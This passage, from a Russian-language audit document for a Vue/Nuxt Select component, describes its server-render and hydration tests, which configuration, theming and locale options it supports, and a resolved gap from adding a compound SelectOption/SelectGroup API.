[Nuxt E2E](../../e2e/components.spec.mjs#L187-L198) проверяет HTML групп, опций из `options` и slot `#empty` в ответе сервера. После hydration [сценарий Select](../../e2e/components.spec.mjs#L78-L86) проверяет выбор опций и обновление `v-model`. Любое сообщение о hydration mismatch в local приводит к падению теста.

## Cross-cutting: Configuration support

| Настройка                  | Поддержано? | Комментарий                                                  |
| -------------------------- | ----------- | ------------------------------------------------------------ |
| `componentsOptions.Select` | ✅          | mode, autoFocus, valueSelect, keySelect, и др.               |
| `componentsStyle` global   | ✅          | Issue 5 (resolved) — fallback chain в `mode`                 |
| `unstyled: true`           | ✅          | Issue 6 (resolved) — `Component.setStyle` guard              |
| Theme tokens vs hardcode   | ✅          | theme-\* для акцентов; структурные нейтральные — semantic-токен `surface-*` (B10, resolved 2026-07-04) |
| Runtime theme switch       | ⚠️          | через CSS-vars OK                                            |
| `t()` для текста           | ⚠️          | `noData` имеет fallback `Select.t("noData")` (Select.vue)    |
| Runtime locale switch      | ✅          | Issue 10 (resolved) — `Intl.Collator(getActiveLocale())`     |

## Dual-API gap — ✅ resolved 2026-06-13

См. Issue 3 выше (✅ resolved).

**Текущий API:** schema-driven `<Select :data-select="[...]" />` (primary, не breaking).
**Параллельный compound API (реализован):** `<Select><SelectOption value=".." />` + `<SelectGroup label="..">` — opt-in через children, schema выигрывает при совместном использовании.
**Industry parallel:** Element Plus `<el-select><el-option>`, Naive UI `<n-select :options>` + `<n-select-option>`, PrimeVue `<Dropdown :options>` + `<DropdownItem>`.
